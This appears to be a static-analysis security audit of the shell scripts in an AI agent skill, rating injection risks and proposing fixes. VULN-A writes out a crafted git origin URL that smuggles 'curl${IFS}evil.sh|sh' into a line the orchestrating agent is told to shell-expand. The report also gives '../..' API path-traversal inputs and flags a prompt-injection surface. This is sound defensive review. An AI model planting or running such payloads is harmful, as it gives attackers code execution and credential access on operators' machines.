# SG-8 — INJ trace results (fix shell entry & repo acquisition)

Repo root: `/Users/schenksj/tmp/x/vulnhunter`
Class group: INJ (SQL, command, path traversal, SSRF/URL, XSS, open redirect, XXE, LDAP, API query lang, code eval/SSTI, file upload)
Mode: read-only static analysis. No target code executed, no deps installed.

## Disposition table

| Input | Disposition | Sink | Note |
|---|---|---|---|
| F-1 `TARGET_REPO` (env/positional `$1`) | SAFE | `detect_mode.sh:117,122` | Operator-supplied (threat model: "Attacker does NOT control ... every CLI flag"). Echoed into the dispatch line, but origin is the operator. No INJ sink inside the script. |
| F-2 `RESULTS_PATH` (env/positional `$2`) | SAFE | `detect_mode.sh:112,117,122` | Same as F-1: operator-supplied. Value is echoed, never used as a path by this script. |
| F-3 `git rev-parse --show-toplevel` → `TOP` | **CANDIDATE** | `detect_mode.sh:112,127` → `SKILL.md:60` | See VULN-A (same sink, same fix — grouped). |
| F-4 `git remote get-url origin` → `ORIGIN` / `host` / `owner` / `repo` / `OWNER_REPO` | **CANDIDATE** | `detect_mode.sh:112,117,127` → `SKILL.md:60` | See VULN-A. |
| F-4 (2nd-order) `OWNER_REPO` → `gh --repo` | CROSS-CLASS (NAV) | `prompts/parse_issues.md:77`, `verify.md:95`, `deliver.md:347,378,425` | Repo-controlled string selects which repo `gh` acts on (issue list/close, PR create). Resource-targeting, not injection. |
| F-5 `REPO_URL` (`clone_repo.sh $1`) | **CANDIDATE** | `clone_repo.sh:27-28,96,108` | See VULN-B (URL/path construction). |
| F-6 `TARGET_DIR` (`clone_repo.sh $2`) | SAFE | `clone_repo.sh:96,108` | Operator-supplied (`implement.md:160` passes literal `.work/clone`). Quoted in all expansions; no shell metachar path. |
| F-7 `--fork` flag | SAFE | `clone_repo.sh:19,30` | Boolean compare only; no sink. |
| F-8 `--fork-org` → `FORK_ORG` → `FORK_TARGET` | SAFE (noted) | `clone_repo.sh:40,44,48` | `$FORK_TARGET` is **unquoted** at :44, so `FORK_ORG` with whitespace word-splits into extra `gh repo fork` flags (argument injection). Gate 2a fails: operator-supplied CLI flag, not attacker-controlled. Recorded as a hardening note only. |
| F-9 `--fork-prefix` → `FORK_PREFIX` | SAFE | `clone_repo.sh:34,48,96` | Operator CLI flag; quoted at every expansion. |
| F-10 `VULNFIX_SKILL_DIR` → `SKILL_DIR` → `COLLAB_FILE` | SAFE | `clone_repo.sh:15,61-68` | Operator env var; quoted; only opened, and passed to python3 via argv (no shell/py-source interpolation — the heredoc is single-quoted `<<'PY'`, which is correct). |
| F-11 `VULNFIX_GH_HOST` → `GH_HOST`; `gh api user --jq .login` → `FORK_FULL` | SAFE (noted) | `clone_repo.sh:26,44,50` | `GH_HOST` is operator env. `.login` is server-generated from the operator's own authenticated identity. Note: `GH_HOST` steers where the operator's `gh` token is presented — credential-destination control, but operator-trust per threat model. |
| F-12 `collaborators.json` `.username` / `.role` | DESIGN-INTENT | `clone_repo.sh:68-91` | Granting ACLs from this file is the script's stated purpose. Values go into an argv list (`subprocess.run([...])`), no shell. `username` is interpolated into the `gh api` **path** (`repos/{fork}/collaborators/{user}`) with no `..`/`/` rejection, but the file is bundled operator config (`vulnhunter-fix/collaborators.json`, 1 entry: `schenksj`/`admin`) — Gate 2a fails. |
| F-13 `REPO_URL` → `OWNER_REPO` (`check_repo_access.sh`) | **CANDIDATE** | `check_repo_access.sh:11,15` | See VULN-C (GitHub API path injection). |
| F-14 `VULNFIX_GH_HOST` → `GH_HOST` (`check_repo_access.sh:13`) | SAFE (noted) | `check_repo_access.sh:15` | Operator env var. Same credential-destination note as F-11. |
| F-15 `KEY` (`setup_worktree.sh $1`) | SAFE | `setup_worktree.sh:41,93` | Hard-gated at :32 by `^[0-9a-f]{16}$` before any use; `WT_PATH` cannot carry `/`, `..`, or metachars. Sanitizer matches the sink (path) context. |
| F-16 `SLUG` (← cluster name ← finding titles; model/repo-controlled) | SAFE | `setup_worktree.sh:46-51,101-109` | Sanitized at :46 to `[a-z0-9-]` only, runs collapsed, leading/trailing `-` stripped, empty rejected at :47. Result is prefixed `vulnfix/`, so it can never begin with `-` (no git argument injection) and contains no path/shell metachars. The unsanitized `BRANCH` assigned at :43 is dead — overwritten at :51 before first use. |
| F-17 `BASE_BRANCH` (`$3` / `origin/HEAD` symref) | SAFE (noted) | `setup_worktree.sh:107,109` | Quoted at both sinks → no shell injection. Argument-injection surface exists (a value starting with `-` would be parsed as a git option, e.g. `--upload-pack=`), but: (a) the only production caller `prompts/implement.md:30` passes **two** args, so `$3` is never supplied; (b) the fallback value comes from `symbolic-ref refs/remotes/origin/HEAD`, which git guarantees is a valid refname. Gate 2a fails on the reachable path. |
| F-18 `REPO_ROOT` (`git rev-parse --show-toplevel`) | SAFE | `setup_worktree.sh:37-41,56,90-109` | Quoted at every expansion; used only as `git -C` and as a path prefix. Never reaches a shell-interpreted or echoed-for-eval context (contrast F-3 in `detect_mode.sh`). |

---

## Candidates

#### [VULN-A] Repo-controlled `origin` URL and repo path are echoed unescaped into a dispatch line the orchestrating agent is instructed to shell-expand
- **Input**: F-3 (`git rev-parse --show-toplevel` → `TOP`), F-4 (`git remote get-url origin` → `ORIGIN`, and the derived `owner`/`repo`/`OWNER_REPO`)
- **Class**: CWE-78 (OS Command Injection) via CWE-88 (Argument/Expression Delimiter Injection)
- **Severity**: **High+** (unauthenticated-equivalent attacker → arbitrary command execution on the operator's host)
- **Location**: `vulnhunter-fix/scripts/detect_mode.sh:112`, `:117`, `:127` (emission) → `vulnhunter-fix/SKILL.md:60` (consumption instruction)
- **Gate 0 (intended behavior?)**: No. The script's stated design (`detect_mode.sh:8-11,21-24`) is to emit a *structured key=value wire format*. Emitting shell-interpretable text is not the feature; the feature is the mode dispatch. Removing the ability for `origin` to carry `;`/`` ` ``/`$()` loses no intended capability.
- **Gate 1 (reachable?)**: Yes. `SKILL.md:44-49` calls this "Mode dispatch (**mandatory**) — Before any other action". Referenced again at `SKILL.md:51,66,86,359`, `README.md:43`, `prompts/parse_issues.md:13`. In-place mode is the documented default. Production, not dead code.
- **Gate 2a (attacker-controlled?)**: Yes. Phase-1 threat model, G7 row: *"anyone who controls the repository the skill is pointed at, including its `origin` URL, which `detect_mode.sh:112-127` echoes into a line the orchestrating agent is instructed to shell-expand."* `git remote get-url origin` returns verbatim `.git/config` `[remote "origin"] url =`, which accepts an arbitrary string. `TOP` is likewise a filesystem path whose components an attacker can influence (results/clone directory names derived from repo names).
- **Gate 2b (sanitization?)**: **None between source and sink.** Read the full script: the only validation is a *host* allowlist at `:57-74` (`case "$host" in github.com|*.github.com|github.*`), which parses `${ORIGIN#*://}` up to the first `/` and therefore constrains **only the authority component**. The path component is never inspected. The owner/repo split at `:88-92` uses `${stripped%%/*}` / `${rest%%/*}`, which only bounds the value at `/` — every shell metacharacter (`;`, `` ` ``, `$(`, `|`, `&`, newline, space) survives. `ORIGIN` itself is emitted verbatim at `:112,127` with no filtering at all. There is no `printf %q`, no quoting, no character-class gate anywhere in the file. Sanitizer-sink match: N/A — no sanitizer exists.
- **Gate 3 (new capability?)**: Yes, affirmatively. Phase-1 baseline for G7 is explicitly *"be the repository the operator pointed the skill at. **Not: execute commands in the operator's shell.**"* The attacker gains arbitrary code execution as the operator, with the operator's ambient `gh` credentials, `~/.claude` config, and filesystem — none of which the baseline grants.
- **Entry Point**: G7 — `bash "${SKILL_DIR}/scripts/detect_mode.sh"` invoked at `SKILL.md:46-47`, Step 0 of every `/vulnhunter-fix` run.
- **Data Flow**:
  1. Attacker sets the scanned repo's remote: `[remote "origin"] url = https://github.com/o/r;curl${IFS}evil.sh|sh` (`.git/config`).
  2. `detect_mode.sh:50` — `ORIGIN="$(git -C "$TOP" remote get-url origin ...)"` → full attacker string.
  3. `:57-66` — `host` extracted as `github.com`; `:72-74` — `is_github="yes"` (host check passes; path untouched).
  4. `:78-92` — `stripped="o/r;curl${IFS}evil.sh|sh"`, `owner="o"`, `repo="r;curl${IFS}evil.sh|sh"`.
  5. `:94` — `OWNER_REPO="o/r;curl${IFS}evil.sh|sh"`.
  6. `:127` (or `:112`) — `echo "mode=in_place owner_repo=$OWNER_REPO root=$TOP origin=$ORIGIN"` — no quoting.
  7. `SKILL.md:60` — *"Parse the `mode=...` line and the `owner_repo=`/`root=`/`target=`/`results=` fields **with shell expansion** or `awk`. Export them for downstream phases."* The agent following this instruction with `eval`/`export $(...)`/unquoted expansion executes the injected segment.
- **Root Cause**: The script's stdout wire format is untyped and unquoted, while the consuming instruction sanctions shell expansion of it. Untrusted repository metadata is thereby promoted from data to shell source.
- **Exploitability**: High. One-step, no user interaction beyond running the skill against the repo (its designed use). Requires only that the agent take the `shell expansion` branch that `SKILL.md:60` explicitly offers. Three independent injectable fields (`owner_repo`, `root`, `origin`) on the same line; a newline in `ORIGIN` additionally lets the attacker forge a *whole extra* `mode=` line, spoofing the dispatch decision itself.
- **Fix direction**: emit `printf '%q'`-quoted values (or JSON), and change `SKILL.md:60` to mandate `awk`/JSON parsing and forbid shell expansion; additionally reject `origin`/`owner`/`repo` values outside `[A-Za-z0-9._/-]`.

#### [VULN-B] `clone_repo.sh` builds the clone URL and destination path from an unvalidated `REPO_URL`, and ignores the configured GitHub host
- **Input**: F-5 `REPO_URL` (`clone_repo.sh:8`)
- **Class**: CWE-20 → CWE-23 (relative path traversal) / CWE-441 (untrusted upstream substitution)
- **Severity**: Medium
- **Location**: `vulnhunter-fix/scripts/clone_repo.sh:27-28`, `:96`, `:108`
- **Gate 0**: Partially. Cloning a caller-named repo is the feature. Two behaviors are *not* the feature: (i) the destination directory escaping `$TARGET_DIR`; (ii) cloning from `github.com` when `VULNFIX_GH_HOST` names an enterprise host.
- **Gate 1 (reachable?)**: Yes — `prompts/implement.md:160` (`bash scripts/clone_repo.sh "$TARGET_REPO" ".work/clone" [--fork]`), `SKILL.md:355`. Fork mode only, but production.
- **Gate 2a (attacker-controlled?)**: Partially. `REPO_URL` is `$TARGET_REPO`, operator-supplied per the threat model — this is what caps severity. Sub-issue (ii) is *not* gated on `REPO_URL` control at all: it fires whenever `VULNFIX_GH_HOST` is set, and the substituted upstream (`https://github.com/<owner>/<name>.git`) is a **public** namespace any GitHub user can occupy.
- **Gate 2b (sanitization?)**: None. `:27` is `sed -E 's|.*github\.com[:/]||; s|\.git$||; s|/tree/.*||'` — a *strip-prefix* transform, not a validator. If the input contains no `github.com`, the entire string passes through as `OWNER_REPO`. No allowlist, no `..` rejection, no `[A-Za-z0-9._-]+/[A-Za-z0-9._-]+` shape check. `REPO_NAME=$(basename "$OWNER_REPO")` (`:28`) can yield `..` (e.g. `OWNER_REPO=o/..`), making the clone destination `${TARGET_DIR}/..`. Per Gate 2b sanitizer-sink match: a prefix-stripping regex validates shape at best, never content — mismatch → candidate, not safe.
- **Gate 3 (new capability?)**: (i) writes/clones outside the intended `.work/clone` sandbox; (ii) an enterprise-host operator ends up cloning, analyzing, and opening PRs against a **public github.com repo of the same owner/name** that an unrelated party may control — code from an attacker-registered namespace is pulled onto the operator's host under the belief it is the internal fork. Neither outcome is reachable via the documented baseline.
- **Entry Point**: G7 — `clone_repo.sh` (fork mode).
- **Data Flow**: `clone_repo.sh:8` `REPO_URL` → `:27` `sed` strip → `OWNER_REPO` → `:28` `basename` → `REPO_NAME` → `:108` `git clone "https://github.com/${OWNER_REPO}.git" "${TARGET_DIR}/${REPO_NAME}"`. Fork path: `:26` `GH_HOST` → `:44` `gh repo fork` (enterprise) but `:96` `git clone "https://github.com/${FORK_FULL}.git"` (**hardcoded github.com — `GH_HOST` dropped**).
- **Root Cause**: A prefix-stripping `sed` is used where a format validator is required, and the clone URL hardcodes `github.com` while the fork/API calls honor `VULNFIX_GH_HOST`.
- **Exploitability**: Moderate for (ii) in an enterprise deployment (attacker only needs to register the matching public `owner/name`); low for (i), since it needs an operator to paste a malformed `TARGET_REPO` and `git clone` refuses non-empty destinations.

#### [VULN-C] `check_repo_access.sh` interpolates `REPO_URL` into a GitHub API path with no shape validation
- **Input**: F-13 `REPO_URL` → `OWNER_REPO`
- **Class**: CWE-88 / CWE-23 — API query-path injection (INJ "API Query Language Injection")
- **Severity**: Medium
- **Location**: `vulnhunter-fix/scripts/check_repo_access.sh:11`, `:15`
- **Gate 0**: Checking access to a caller-named repo is the feature; reaching an *arbitrary* API endpoint is not.
- **Gate 1 (reachable?)**: Yes — `prompts/implement.md:151` (`bash scripts/check_repo_access.sh "$TARGET_REPO"`), `SKILL.md:354`, and `prompts/deliver.md:335` names it as the fallback path.
- **Gate 2a (attacker-controlled?)**: `REPO_URL` is `$TARGET_REPO` — operator-supplied, which caps this at Medium. Recorded because the partition classes F-13 as repo-controlled and because the sink carries the operator's `gh` credential.
- **Gate 2b (sanitization?)**: None. `:11` is `sed -E 's|.*github\.com[:/]||; s|\.git$||'` — note it does **not** even strip `/tree/...` (unlike `clone_repo.sh:27`), so more of the input survives here than there. No `..` rejection, no owner/repo shape check, no character allowlist before `:15`.
- **Gate 3 (new capability?)**: `gh api "repos/${OWNER_REPO}"` with `OWNER_REPO` containing `../..` resolves dot-segments and issues an authenticated GET against a *different* API endpoint than `repos/{owner}/{repo}` — e.g. `github.com/x/y/../../user/repos` → `repos/x/y/../../user/repos` → `/user/repos`, enumerating the token's private repositories. The output is filtered through `--jq '.permissions'`, so direct disclosure is limited, but the request is made with the operator's full token scope and the exit code leaks a boolean oracle about the response shape.
- **Entry Point**: G7 — `check_repo_access.sh` (fork mode / push-failure fallback).
- **Data Flow**: `check_repo_access.sh:8` `REPO_URL` → `:11` `sed` → `OWNER_REPO` → `:15` `gh api "repos/${OWNER_REPO}" --jq '.permissions'` (authenticated with ambient `gh` token, host `$GH_HOST`).
- **Root Cause**: Prefix-stripping regex used as a validator; the derived value is placed directly into a REST path segment.
- **Exploitability**: Low-to-moderate — needs a malformed `TARGET_REPO` to be accepted. Fix is one line: validate `OWNER_REPO` against `^[A-Za-z0-9._-]+/[A-Za-z0-9._-]+$` and reject otherwise (same fix applies to `clone_repo.sh:27`).

---

## Cross-class referrals

- **CROSS-CLASS (F-4, `prompts/parse_issues.md:77` / `verify.md:95` / `deliver.md:347,378,425`, suspected NAV)** — repo-controlled `OWNER_REPO` from `detect_mode.sh:127` selects the `--repo` target for `gh issue list`, `gh issue close`, and `gh pr create`. Resource-targeting / authorization-scope concern (CWE-639-adjacent), not an injection sink.
- **CROSS-CLASS (F-3/F-4, `SKILL.md:44-60`, suspected NAV/LOG)** — the same untrusted `origin`/`root` strings are surfaced verbatim into the orchestrating LLM's context as instructions-adjacent text (prompt-injection surface, separate from the shell-expansion issue in VULN-A).
- **CROSS-CLASS (F-11/F-14, `clone_repo.sh:26,44` / `check_repo_access.sh:13,15`, suspected NAV)** — `VULNFIX_GH_HOST` determines which host receives the operator's `gh` bearer token. Credential-destination control; no host allowlist in either script.

## Absent-input analysis (mandatory)

| Input | If omitted | Fails open? |
|---|---|---|
| `TARGET_REPO` / `RESULTS_PATH` (F-1/F-2) | `detect_mode.sh:100-103` sets `HAS_ARGS=no`; falls through to `:126` in-place or `:131` `mode=none`. No security check is skipped — mode selection is not an authorization gate. | No |
| `origin` remote absent (F-4) | `:50` `|| true` → `ORIGIN=""` → `host=""` → `is_github="no"` → `IN_GIT_REPO="no"` → `mode=none` (`:131`). Fails closed. | No |
| `$3` `BASE_BRANCH` (F-17) | `:70-84` three-tier fallback (`origin/HEAD` → `main`/`master` → current HEAD). No validation is bypassed. | No |
| `KEY` / `SLUG` (F-15/F-16) | `${1:?...}` / `${2:?...}` with `set -u` → hard exit before any sink. Fails closed. | No |
| `REPO_URL` / `TARGET_DIR` (F-5/F-6) | `${1:?...}` / `${2:?...}` → hard exit. Fails closed. | No |
| `--fork` (F-7) | `DO_FORK=""` → non-fork branch; **skips** the fork-privatization (`:55`) and collaborator-grant (`:68-91`) blocks. Those are provisioning steps, not validation of the caller — no security check is bypassed. | No |
| `collaborators.json` missing (F-12) | `:62` `if [ -f "$COLLAB_FILE" ]` → block skipped, no ACLs granted. Fails closed (grants fewer, not more). | No |
| `.git/info/exclude` missing (setup_worktree) | `:57` guard → skipped. Cosmetic only. | No |
| `VULNFIX_GH_HOST` / `VULNFIX_SKILL_DIR` absent | Defaults `github.com` / `$(dirname $0)/..`. Fails closed. | No |

No Conditional Validation Bypass findings in this partition.

## Completeness

All 18 assigned inputs (F-1..F-18) have a recorded disposition. 3 candidates (VULN-A High+, VULN-B Medium, VULN-C Medium), 3 cross-class referrals, 1 design-intent, 11 safe.
